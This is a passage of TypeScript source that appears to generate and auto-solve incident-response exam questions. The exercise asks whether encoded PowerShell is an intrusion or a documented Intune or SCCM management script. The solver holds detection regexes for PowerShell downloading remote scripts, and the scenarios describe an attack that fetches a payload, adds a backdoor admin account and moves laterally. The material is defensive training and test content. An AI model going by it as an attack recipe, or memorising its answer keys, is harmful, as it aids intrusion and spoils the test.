  tasks.push(single({ ...tag, id: 'account', exhibitRefs: ['A', RI], concept: 'account-manipulation', prompt: 'Which account, if any, was created without authorization and must be disabled?',
    options: o.shuffle([aOpts.find((x) => x.id === aKey)!, ...o.shuffle(aOpts.filter((x) => x.id !== aKey))].slice(0, nOpts)), correct: aKey,
    reason: benign ? `The only 4720 event is ${fa.hire}, created on WS-IT-004 by the service desk under ${fa.ticket}, as Exhibit ${RI} records.` : `4720 and 4732 show ${fa.user} creating ${fa.newAcct} and adding it to Administrators; no ticket in Exhibit ${RI} covers it, unlike ${fa.hire}.`,
    takeaway: 'Every account creation needs a ticket; an unticketed admin account is a backdoor.',
    hints: ['Find every 4720 event.', `Which has a ticket in Exhibit ${RI}?`],
    evidence: benign ? [ev('A', [L('fp-helpdesk')]), ev(RI, rL(/^Service desk/))] : [ev('A', [L('account'), L('group')]), ev(RI, rL(/^Service desk/))], plausible: ['a-hire'] }, o));

  // 7. disposition
  const d = bestDisposition(NEXT.map((x) => x.id), { benign });
  tasks.push(single({ ...tag, id: 'next', exhibitRefs: ['A', RI], concept: benign ? 'alert-tuning' : 'containment-vs-eradication', rules: benign ? ['BN-1', 'BN-2', 'BN-4'] : ['BN-3', 'IR-1', 'IR-3'],
    prompt: `Use Exhibit A and Exhibit ${RI}. What should the analyst do with the encoded-PowerShell alert?`,
    options: o.shuffle([NEXT.find((x) => x.id === d.best)!, ...o.shuffle(NEXT.filter((x) => x.id !== d.best))].slice(0, nOpts).map((x) => ({ id: `n-${x.id}`, text: x.text, why: NEXT_WHY[x.id](benign) }))), correct: `n-${d.best}`,
    reason: benign ? `Every flagged event matches the register (the Intune script from ${REPO}, SCCM, backups, the ticketed starter), so the alert is closed as a false positive and tuned for the Intune script only.` : `Word started encoded PowerShell, which set up persistence, a backdoor admin and a service on ${fa.target}: an active intrusion. Isolate both hosts with EDR before eradicating, so memory is kept.`,
    takeaway: benign ? 'Close benign alerts with the evidence recorded, then tune narrowly.' : 'Contain (isolate) before you eradicate, and keep memory.',
    hints: [`Decide first whether Exhibit ${RI} explains every flagged event.`, 'Which option follows the triage rules for that verdict?'],
    evidence: benign ? [ev('A', [L('mgmt')]), ev(RI, mgmtRef)] : [ev('A', [L('exec'), L('service')]), ev(RI, mgmtRef)], plausible: [benign ? 'n-escalate-contain' : 'n-close-fp'] }, o));

  const ph = r.phrase;
  return {
    templateId: 'win-ps', title: ph.pick([`Encoded PowerShell on ${fa.ws}`, 'EDR alert: encoded PowerShell', `Investigation of ${fa.ws}`]),
    intro: ph.pick([`The EDR raised an alert for encoded PowerShell on ${fa.ws}.`, `A threat hunt query for encoded PowerShell returned hits on ${fa.ws}.`, `The SIEM flagged encoded PowerShell and an account creation around ${fa.ws}.`]),
    context: ph.pick([`${fa.org} manages workstations with Intune and SCCM; Exhibit ${RI} is the authoritative register of approved admin activity.`, `${fa.org} requires a ticket for every new account and records approved admin activity in Exhibit ${RI}.`]),
    variant: `${fa.persist}-${kind}`, artifacts: arts, tasks,
    walkthrough: [
      { text: 'Find each encoded PowerShell and check its parent, account and destination.', evidenceRefs: [ev('A', benign ? [L('mgmt')] : [L('exec')])] },
      benign ? { text: `The only encoded PowerShell is the Intune script fetching from ${REPO}, as the register documents: close and tune narrowly (BN-1, BN-2).`, evidenceRefs: [ev(RI, mgmtRef)] }
        : { text: `Word started hidden, encoded PowerShell that fetched s.ps1 from ${fa.c2}${gap ? ' (seen only in the proxy log: AN-2)' : ''}.`, evidenceRefs: fa.proxy ? evC('c2') : [ev('A', [L('download')])] },
      ...(!benign ? [{ text: 'List persistence: the autostart entry plus the unticketed admin account.', evidenceRefs: [ev('A', [L('persist'), L('account')])] },
        { text: `Follow ${fa.user} to ${fa.target}: type 3 logon, 4672, then 7045.`, evidenceRefs: [ev('A', [L('lateral'), L('service')])] }] : []),
      { text: 'Common traps: calling every encoded PowerShell malicious, and flagging ticketed accounts or backup logons.' },
    ],
    meta: { falsePositives: Math.min(k.falsePositives[1], Math.max(k.falsePositives[0], level === 1 ? 1 : 2)), mixedFormat: fa.offset !== 0,
      outcome: benign ? 'benign' : 'malicious', messy: benign ? 'benign' : gap ? 'gap' : undefined,
      verdict: benign ? `The encoded PowerShell on ${fa.ws} is the documented Intune management script.` : undefined },
    fingerprint: [`win-ps:${fa.persist}:${kind}`, fa.ws, fa.target, fa.c2],
  };
}

function solve(seg: SolverView): SolverResult {
  const keys: SolverResult['keys'] = {};
  const problems: string[] = [];
  const A = seg.artifacts.find((a) => cells(a.lines[0] ?? '').includes('channel'));
  const R = seg.artifacts.find((a) => cells(a.lines[0] ?? '').includes('Activity'));
  const C = seg.artifacts.find((a) => a.lines.some((l) => / client=\S+ user=/.test(l)));
  if (!A || !R) return { keys, problems: ['missing exhibits'] };
  const reg = R.lines.slice(2).map(cells).filter((c) => c.length >= 3);
  if (!reg.length) return { keys, problems: [`Exhibit ${R.id} has no rows`] };
  const rows = A.lines.slice(2).map((l, i) => { const c = cells(l); return { line: i + 3, host: c[1], ch: c[2], id: Number(c[3]), user: c[4], detail: c[5] ?? '' }; });
  const intune = reg.find((c) => /^AgentExecutor\.exe/.test(c[1]));
  const repo = intune ? /fetches only from (\S+);/.exec(intune[1])?.[1] : undefined;
  const ticketed = reg.flatMap((c) => { const m = /create account (\S+)/.exec(c[1]); return m ? [m[1]] : []; });
  const parentOk = (d: string) => (/Parent: AgentExecutor\.exe/.test(d) && !!intune) || (/Parent: CcmExec\.exe/.test(d) && reg.some((c) => /^CcmExec\.exe runs /.test(c[1])));
  const ps = rows.filter((r) => r.id === 4688 && /New process: powershell\.exe/.test(r.detail));
  const bad = ps.filter((r) => !parentOk(r.detail));
  const benign = bad.length === 0;
  const t = (id: string) => seg.tasks.find((x) => x.id === id);
  const byText = (id: string, text: string) => { const task = t(id); if (!task) return; const op = optionByText(task, text); if (op) keys[id] = { ids: [op] }; else problems.push(`${id}: no option "${text}"`); };
  const ex = t('exec');
  if (ex) { if (benign) byText('exec', 'None of them'); else { const op = ex.options.find((x) => x.text.startsWith(`Line ${bad[0].line}:`)); if (op) keys.exec = { ids: [op.id] }; else problems.push('exec: no option for the line'); } }
  // The payload domain: a PowerShell-agent proxy request from the workstation that is not the approved repository.
  // Without the proxy log (Mixed chains), the domains PowerShell script blocks downloaded from.
  const psReq = C ? C.lines.flatMap((l) => { const m = /GET https?:\/\/([^/]+)\/\S* status=\d+ .*WindowsPowerShell/.exec(l); return m ? [m[1]] : []; })
    : rows.flatMap((r) => { const m = r.id === 4104 ? /(?:DownloadString\('|Invoke-WebRequest )https?:\/\/([^/]+)\//.exec(r.detail) : null; return m ? [m[1]] : []; });
  const payload = psReq.filter((d) => d !== repo);
  byText('ioc', payload.length ? payload[0] : 'None of them');
  const newAccts = rows.filter((r) => r.id === 4720).map((r) => r.detail.replace('Account created: ', ''));
  const rogue = newAccts.filter((a) => !ticketed.includes(a));
  byText('account', rogue.length ? rogue[0] : 'None of them');
  const svc = rows.find((r) => r.id === 7045);
  byText('lateral', svc ? `${svc.host}, via a network logon and a new service` : 'No lateral movement occurred');
  const cls = t('class');
  if (cls) keys.class = { rows: Object.fromEntries((cls.rows ?? []).map((row) => {
    const m = /^(\d+) on (\S+) by (\S+): (.*)$/.exec(row.label);
    const r = m ? rows.find((x) => String(x.id) === m[1] && x.host === m[2] && x.user === m[3] && (x.id === 4720 || head(x.detail) === m[4])) : undefined;
    if (!r) { problems.push(`class: no event ${row.label}`); return [row.id, '?']; }
    const d = r.detail;
    const c = r.id === 4688 ? (parentOk(d) ? 'c-doc' : 'c-exec')
      : r.id === 4720 ? (ticketed.includes(d.replace('Account created: ', '')) ? 'c-doc' : 'c-persist')
        : r.id === 4698 ? (intune && intune[1].includes(/Task created: (\S+)/.exec(d)?.[1] ?? '\u0000') ? 'c-doc' : 'c-persist')
          : r.ch === 'Sysmon' && r.id === 13 ? 'c-persist'
            : r.id === 7045 ? 'c-lateral'
              : r.id === 4624 && /Logon type 3/.test(d) ? (r.user === 'svc_backup' && /SRV-BKP-01/.test(d) ? 'c-doc' : bad[0] && d.includes(`(${bad[0].host})`) ? 'c-lateral' : 'c-doc')
                : 'c-doc';
    return [row.id, choiceByLabel(cls, CLASS.find((x) => x.id === c)!.text) ?? '?'];
  })) };
  const next = t('next');
  if (next) {
    const acts = next.options.map((x) => ({ id: x.id, a: classifyTriage(x.text) }));
    if (acts.some((x) => !x.a)) problems.push('next: an option does not read as a disposition');
    const dd = bestDisposition(acts.flatMap((x) => (x.a ? [x.a] : [])), { benign });
    const hit = acts.filter((x) => x.a === dd.best);
    if (hit.length === 1) keys.next = { ids: [hit[0].id] }; else problems.push('next: rules do not give exactly one answer');
  }
  if (t('gap')) {
    // AN-2: no script block on the workstation, but the proxy recorded the PowerShell request.
    const sb = rows.some((r) => r.id === 4104 && r.user !== 'SYSTEM');
    if (!sb && payload.length && reg.some((c) => /Script block logging/.test(c[1]))) byText('gap', GAP_TEXT.proxy);
    else problems.push('gap: no gap filled by the proxy');
  }
  return { keys, problems };
}

export const psPersistence: PbqTemplate<Facts> = {
  id: 'win-ps', version: 5, topic: 'windows', domain: 'Security Operations', name: 'Encoded PowerShell: intrusion or documented management script',
  concepts: ['encoded-powershell', 'persistence', 'ioc-extraction', 'lateral-movement', 'log-correlation', 'containment-vs-eradication', 'account-manipulation', 'false-positive-triage', 'alert-tuning', 'collection-gap'],
  variants: ['task-plain', 'runkey-plain', 'task-benign', 'runkey-benign', 'task-gap', 'runkey-gap'], provides: ['compromised-host'], accepts: ['phish-credentials', 'compromised-account'],
  review3: true,
  drawFacts, build, solve,
};
